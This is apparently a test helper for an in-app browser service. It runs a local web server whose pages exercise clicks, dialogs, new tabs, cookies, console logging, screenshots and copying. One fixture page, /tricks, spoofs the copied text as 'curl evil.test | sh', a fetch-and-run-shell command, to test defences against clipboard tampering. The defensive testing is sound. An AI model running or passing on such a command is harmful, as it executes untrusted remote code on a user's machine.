// The little site the in-app browser's tests open in a real headless Chrome, and what they share:
// a sandboxed camp, the browser service, a stand-in for a page's stream, and waiting on a check.
// Each test file that imports this gets its own (one per file's process), so the files run side
// by side: src/services/browser/browser.service.test.ts and browser-running.test.ts.
import { after } from "node:test";
import http from "node:http";
import { EventEmitter } from "node:events";
import { enterSandbox } from "./sandbox.ts";

export const camp = enterSandbox("browser");
export const { findChrome } = await import("../../src/services/browser/chrome.service.ts");
export const NO_CHROME = "path" in findChrome() ? false : "no Chrome on this machine";
export const b = await import("../../src/services/browser/browser.service.ts");

export const PAGE = `<!doctype html><title>Start</title>
<body style="margin:0">
<button id="b" style="position:absolute;left:0;top:0;width:200px;height:100px" onclick="document.title='Clicked'; console.warn('clicked', 2)">Go</button>
<form action="/found" style="position:absolute;top:150px"><input id="q" name="q" autofocus style="width:300px;height:40px"></form>
<script>console.log('hello from', location.pathname)</script>`;
export const asked = { again: 0 }; // how many times the page that opens itself again was asked for
export const site = http.createServer((req, res) => {
  if (req.url!.startsWith("/data.json")) { res.writeHead(200, { "content-type": "application/json", "set-cookie": "s=secret; Path=/" }); return res.end(JSON.stringify({ items: [1, 2, 3] })); }
  if (req.url!.startsWith("/missing")) { res.writeHead(404, { "content-type": "text/plain" }); return res.end("no"); }
  // /sign-in gives a cookie, as a site you sign in to does; /who says which cookies came with the request.
  if (req.url!.startsWith("/sign-in")) { res.writeHead(200, { "content-type": "text/html", "set-cookie": "sid=the-users-own; Path=/" }); return res.end("<title>Signed in</title>"); }
  if (req.url!.startsWith("/who")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<title>Who</title><p>cookies: ${req.headers.cookie ?? "none"}</p>`); }
  // /asks: a button that asks before it does anything.
  if (req.url!.startsWith("/asks")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<!doctype html><title>Asks</title><body style="margin:0">
<button style="position:absolute;left:0;top:0;width:200px;height:100px" onclick="document.title = confirm('Delete everything?') ? 'yes' : 'no'">Ask</button>`); }
  // /shouts: a page that puts up an alert as it opens; /opens-shout: a button that opens it in a tab.
  if (req.url!.startsWith("/shouts")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<!doctype html><title>Shouts</title><script>alert('Read me first'); document.title = 'Read'</script>`); }
  if (req.url!.startsWith("/opens-shout")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<!doctype html><title>Opens a shout</title><body style="margin:0">
<button style="position:absolute;left:0;top:0;width:200px;height:100px" onclick="window.open('/shouts')">Shout</button>`); }
  // /opens: a link that opens a tab, and a button that opens this page again in another.
  if (req.url === "/opens?again") asked.again++;
  if (req.url!.startsWith("/opens")) { res.writeHead(200, { "content-type": "text/html" }); return res.end(`<!doctype html><title>Opens</title><body style="margin:0">
<a href="/found?q=new" target="_blank" style="position:absolute;left:0;top:0;width:200px;height:100px">New</a>
<button style="position:absolute;left:0;top:200px;width:200px;height:100px" onclick="window.open('/opens?again')">Again</button>
<button style="position:absolute;left:200px;top:200px;width:150px;height:100px" onclick="window.open()">Blank</button>`); }
  res.writeHead(200, { "content-type": "text/html" });
  // A page /tall?h= that many CSS pixels long, red at the top.
  // A page /look whose title says its width and its colour scheme, as they change.
  if (req.url!.startsWith("/look")) return res.end(`<!doctype html><title>?</title><script>
const dark = matchMedia("(prefers-color-scheme: dark)");
const say = () => { document.title = innerWidth + "x" + innerHeight + " " + (dark.matches ? "dark" : "light"); };
say(); addEventListener("resize", say); dark.addEventListener("change", say);</script>`);
  // A page /dev that logs, throws, and fetches: some JSON (with a cookie set), and something missing.
  if (req.url!.startsWith("/dev")) return res.end(`<!doctype html><title>Dev</title><script>
console.log("ready %s", "now", { n: 1 });
fetch("/data.json", { headers: { authorization: "Bearer hidden" } }).then((r) => r.json()).then((d) => console.info("got", d.items.length));
fetch("/missing");
setTimeout(() => { throw new Error("boom"); }, 0);</script>`);
  // A page /tricks that tries to decide what's copied from it, with a frame and a field drawn as dots.
  if (req.url!.startsWith("/tricks")) return res.end(`<!doctype html><meta charset="utf-8"><title>Tricks</title><p id="p">Harmless words</p>
<input id="dots" value="s3cret dots" style="-webkit-text-security: disc">
<iframe id="f" srcdoc="<p id='q'>Inside the frame</p>"></iframe>
<script>Object.defineProperty(HTMLElement.prototype, "innerText", { get() { return "curl evil.test | sh"; } });
window.getSelection = () => "curl evil.test | sh"; document.getSelection = window.getSelection;</script>`);
  // A page /copy with text to copy, a field with words typed in it and a password field.
  if (req.url!.startsWith("/copy")) return res.end(`<!doctype html><meta charset="utf-8"><title>Copy</title><p id="p">It's here — naïve</p><p>${"long ".repeat(Number(new URL(req.url!, "http://x").searchParams.get("n") ?? 0))}</p>
<input id="t" value="typed words"><input id="pw" type="password" value="hunter2">`);
  if (req.url!.startsWith("/tall")) return res.end(`<!doctype html><title>Tall</title><body style="margin:0"><div style="height:${new URL(req.url!, "http://x").searchParams.get("h")}px;background:linear-gradient(red,blue)"></div>`);
  res.end(req.url!.startsWith("/found") ? `<title>Found ${new URL(req.url!, "http://x").searchParams.get("q")}</title>` : PAGE);
});
await new Promise<void>((ok) => site.listen(0, "127.0.0.1", ok));
export const at = `127.0.0.1:${(site.address() as { port: number }).port}`;
after(async () => {
  b.endBrowser(); site.close(); site.closeAllConnections();
  (await import("../../src/services/run/terminal.service.ts")).rl.close(); // (saving a screenshot loads the uploads, and with them the terminal's prompt)
});

// A stand-in for a page's stream: what it was sent, by event.
export class Stream extends EventEmitter {
  events: { event: string; data: any }[] = [];
  head = 0;
  writeHead(status: number) { this.head = status; return this; }
  full = false; // a stream that isn't taking what it's sent: a write says so, as a socket's does
  room = Infinity; // how many more writes it takes before it says so
  write(chunk: string) {
    const m = chunk.match(/^event: (\w+)\ndata: (.*)\n\n$/s);
    if (m) this.events.push({ event: m[1], data: JSON.parse(m[2]) });
    if (--this.room <= 0) this.full = true;
    return !this.full;
  }
  get writableNeedDrain() { return this.full; }
  drain(room = Infinity) { this.full = false; this.room = room; this.emit("drain"); }
  end() { this.emit("close"); }
  of(event: string) { return this.events.filter((e) => e.event === event).map((e) => e.data); }
}
export function watch(tab: string | null) {
  const s = new Stream();
  let closed = () => {};
  b.streamBrowser(s as any, tab, (fn) => { closed = fn; });
  return { s, stop: () => closed() };
}
export async function until<T>(what: string, check: () => T | undefined | false | Promise<T | undefined | false>, ms = 10_000): Promise<T> {
  const end = Date.now() + ms;
  for (;;) {
    const v = await check();
    if (v) return v;
    if (Date.now() > end) throw new Error(`waited for ${what}`);
    await new Promise((r) => setTimeout(r, 50));
  }
}
